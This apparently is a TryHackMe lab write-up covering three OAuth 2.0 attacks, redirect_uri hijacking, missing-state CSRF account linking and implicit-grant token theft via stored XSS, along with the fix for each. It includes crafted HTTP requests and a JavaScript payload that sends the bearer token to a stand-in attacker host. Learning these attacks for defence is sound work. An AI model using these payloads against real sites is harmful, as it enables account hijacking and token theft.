---
title: "TryHackMe: OAuth 2.0 Vulnerabilities"
description: "Three OAuth exploitation scenarios — redirect_uri manipulation, missing-state CSRF/account-linking, and implicit-grant token theft via stored XSS — plus the one fix that closes each."
date: 2026-12-06
categories: [TryHackMe, Web]
tags: [oauth, authentication, access-control, xss, csrf]
severity: High
draft: false
---

<!--
  Based on the author's own notes from the TryHackMe OAuth 2.0 Security room
  (see https://github.com/0xenamulhq/WEB1-Certification-Preparation,
  WEB1-Path/01-Authentication/04.Oauth-Vulns.md). The source notes describe a
  self-contained lab environment in general terms (component roles, request
  shapes), so this write-up stays at the same conceptual level rather than
  inventing specifics that weren't actually captured.
-->

**Framework:** OAuth 2.0 (RFC 6749) · **Flows in scope:** Authorization Code, Implicit, Resource Owner Password Credentials, Client Credentials · **Tools:** Burp Suite, browser DevTools

OAuth 2.0 is an authorization framework, not an authentication protocol — a distinction that matters here, because none of the three bugs below are cryptographic weaknesses. Each one is a flow-validation step the implementation quietly skipped. Four parties take part: the **resource owner** (the user), the **client** (the app requesting access), the **authorization server** (which authenticates the user and issues tokens), and the **resource server** (which accepts those tokens). Two parameters carry almost all of the security-relevant work in the flow — `redirect_uri`, which tells the authorization server where to send the response, and `state`, which binds that response back to the session that originally requested it — so we went after both of them, then looked at what happens when the access token itself is handed to the browser in the clear.

## 1. Hijacking the authorization code via redirect_uri manipulation

We started by looking at how the authorization server validated `redirect_uri`. A loose validator — one that accepts an untrusted subdomain, a substring match, or any destination that was never actually pre-registered — lets us simply ask the server to send the response somewhere we control:

```http
GET /oauthdemo/oauth_login/?redirect_uri=http://attacker-controlled.example/callback HTTP/1.1
Host: auth.example.com
```

Once the victim authenticates and approves the request, the authorization server's redirect carries the one-time authorization code straight to our page instead of the legitimate client:

```http
HTTP/1.1 302 Found
Location: http://attacker-controlled.example/callback?code=AUTHORIZATION_CODE
```

A few lines of JavaScript on that page read the code off `window.location.search` and exfiltrate it to us. This didn't hand us a full account takeover by itself — a code that's short-lived, single-use, bound to the registered `redirect_uri`, and protected by PKCE still requires the `code_verifier` to redeem, which we never had. That's exactly why exact-match redirect validation and PKCE are treated as complementary controls rather than substitutes for each other: beating one without the other still leaves you empty-handed.

## 2. Forcing an account link with a missing state parameter

This one is easy to misread at first, because we weren't stealing the victim's code — we used our own. We logged into the client application as ourselves, triggered an OAuth flow (a "sync my contacts" feature), and walked away with a valid authorization code tied to our own external account. The next step was getting the victim's browser — already authenticated to the client app — to visit a crafted callback URL carrying that code:

```http
GET /callbackcsrf.php?code=ATTACKERS_OWN_AUTH_CODE HTTP/1.1
Host: client.example.com
Cookie: session=VICTIM_SESSION
```

Because the client never generated or validated a `state` value, it had no way to tell this authorization response wasn't the one it originally issued for this session. It processed our code using the victim's authenticated session, linking our external OAuth identity to their account. From there, the impact is entirely a function of what the application lets a linked account do — this is a CSRF bug wearing an OAuth costume, and it should be tested exactly like one.

## 3. Chaining the implicit grant with stored XSS to steal a bearer token

For the third scenario, we turned to `response_type=token` — the Implicit Grant — which returns the access token directly in the URL fragment instead of as an exchangeable code:

```text
http://client.example.com/callback.php#access_token=ABC123&token_type=Bearer
```

The fragment never reaches the server, but any JavaScript already running on that page can read it via `window.location.hash`. The same application had an unrelated stored-XSS flaw — user-submitted content echoed back without output encoding — which gave us exactly that. Our stored payload ran in the victim's browser on the callback page, parsed the fragment, and exfiltrated the token with a simple image-beacon request that needs no CORS exception:

```javascript
var hash = window.location.hash.substr(1);
var params = hash.split('&').reduce(function (res, item) {
  var [k, v] = item.split('=');
  res[k] = v;
  return res;
}, {});
new Image().src = 'https://attacker.example/steal?token=' + params.access_token;
```

Neither bug was catastrophic on its own — a fragment-exposed token with no way to read it, or an XSS sink on a page with nothing worth stealing. Chained together, they completed a full token-theft path from page load to exfiltrated bearer token.

## Conclusion

1. Looser-than-exact `redirect_uri` validation let us redirect a legitimate authorization code to a page we controlled.
2. A missing `state` parameter let us force our own authorization code into the victim's session, with no way for the client to detect the mismatch.
3. The implicit grant's fragment-exposed token, combined with an unrelated stored-XSS bug, gave us a full client-side path to a stolen bearer token.

None of these three bugs lives in OAuth's cryptography — each is a validation step the spec makes *possible* to skip, not one a secure implementation can afford to. The fixes are correspondingly unglamorous: exact-match `redirect_uri` validation against a pre-registered allowlist, a random `state` value generated, session-bound, and checked on every return, and retiring the implicit grant in favor of Authorization Code + PKCE so no token ever has to pass through a URL fragment in the first place — paired with fixing the output-encoding bug that made the XSS possible at all.

## References

- [RFC 6749 — The OAuth 2.0 Authorization Framework](https://www.rfc-editor.org/rfc/rfc6749)
- [OWASP Cheat Sheet Series — OAuth 2.0 and OpenID Connect](https://cheatsheetseries.owasp.org/cheatsheets/OAuth2_Cheat_Sheet.html)
- The private study workspace's OAuth 2.0 page, which covers the full protocol (flows, PKCE, OpenID Connect boundaries) alongside these three scenarios in more depth.
